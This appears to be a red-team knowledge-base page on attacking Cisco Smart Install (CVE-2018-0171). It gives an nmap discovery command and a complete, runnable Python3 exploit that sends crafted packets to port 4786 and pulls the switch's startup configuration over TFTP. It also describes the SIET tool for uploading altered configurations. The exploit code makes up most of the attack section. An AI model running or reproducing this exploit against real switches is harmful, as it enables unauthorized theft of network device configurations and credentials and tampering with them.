# Cisco Smart Install

[Cisco Smart Install (SMI)](https://www.cisco.com/c/en/us/td/docs/switches/lan/smart_install/configuration/guide/smart_install/concepts.html) is a Plug-N-Play feature that provides Zero-Touch deployment for Cisco Switches. SMI communicates on TCP Port 4786 and could not be disabled in earlier versions of Cisco IOS; which made it vulnerable to [CVE-2018-0171](https://www.cisco.com/c/en/us/support/docs/csa/cisco-sa-20180328-smi2.html?dtid=osscdc000283).

SMI was eventually downgraded and catagorized as *Cisco IOS Smart Install Protocol Misuse*; which is evident by the informational finding from [Nessus](https://www.tenable.com/plugins/nessus/99233). However, if a password is not set, or easily guessed, the Cisco device is vulnerable to CVE-2018-0171.

## Discovery
Using the Cisco Smart Install Exploitation Tool (SIET) [NSE script](https://github.com/frostbits-security/SIET/blob/master/cisco-siet.nse), NMAP can identify if the Cisco target is vulnerable to CVE-2018-0171.

```nmap <ip_address> -p 4786 --script cisco-siet.nse```

[![Cisco-SMI-Nmap.png](https://bookstack.optivlabs.com/uploads/images/gallery/2022-03/scaled-1680-/NSHciM8r9frAXooT-cisco-smi-nmap.png)](https://bookstack.optivlabs.com/uploads/images/gallery/2022-03/NSHciM8r9frAXooT-cisco-smi-nmap.png)
## Exploitation
### Remote Code Execution (RCE)
The RCE of [cisco.py](https://github.com/ChristianPapathanasiou/CiscoSmartInstallExploit), connects to the target and attempts to download the configuration file via tftpy.

Note: this script is easily modifable for use with Python3. (Updated the cisco script to use python3, messing around with Python2 on an RTA is dangerous water - PM @bharty15 on KB)

```
#!/usr/bin/python3
#
# C. Papathanasiou (2018)
# Cisco Smart Install Exploit
# CVE-2018-0171
# Python3 Version


import socket
import sys
import time
import os
import tftpy
import codecs
decode_hex = codecs.getdecoder("hex_codec")
string = decode_hex("00000001000000010000000A00000050FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF555CCA6800000000000000000000000000000000FFFFFFFF00000001")[0]
string2 = decode_hex("000000010000000100000008000001680001001400000001000000000021D863A560000000020154636F6E66696775726520746674702D736572766572206E7672616D3A737461727475702D636F6E666967000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000")[0]
ip = sys.argv[1]
port = 4786
srvsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srvsock.settimeout(3)
srvsock.connect((ip, port))
print ("sending packets")
srvsock.sendall(string)
srvsock.sendall(string2)
srvsock.close()
print ("sleeping 5 seconds")
time.sleep(5)
print ("downloading config")
filename = "%s-config" % sys.argv[1]
try:
        client = tftpy.TftpClient(sys.argv[1], 69)
        client.download('startup-config', filename)
        print ("config downloaded!")
except:
        print ("failed")
```

```python3 cisco.py <ip_address>```

[![Cisco-SMI-RCE.png](https://bookstack.optivlabs.com/uploads/images/gallery/2022-03/scaled-1680-/PUstbuf8KMs5k8xV-cisco-smi-rce.png)](https://bookstack.optivlabs.com/uploads/images/gallery/2022-03/PUstbuf8KMs5k8xV-cisco-smi-rce.png)

### Smart Install Exploitation Tool
The SIET can be leverage to upload and download conifiguration files with a TFTP server. The author of this tool recently converted the Python2 project to Python3.

When making configuration changes and uploading a configuration file, SIET issues a device reboot so that the configuration changes are committed to the *startup config* . However, SIET can modify individual configuration changes and may not require a reboot to commit those changes for Cisco IOS versions 15.2(2)E and greater.

[![Cisco-SMI-SIET.png](https://bookstack.optivlabs.com/uploads/images/gallery/2022-03/scaled-1680-/08nWkhWiCl62gmAM-cisco-smi-siet.png)](https://bookstack.optivlabs.com/uploads/images/gallery/2022-03/08nWkhWiCl62gmAM-cisco-smi-siet.png)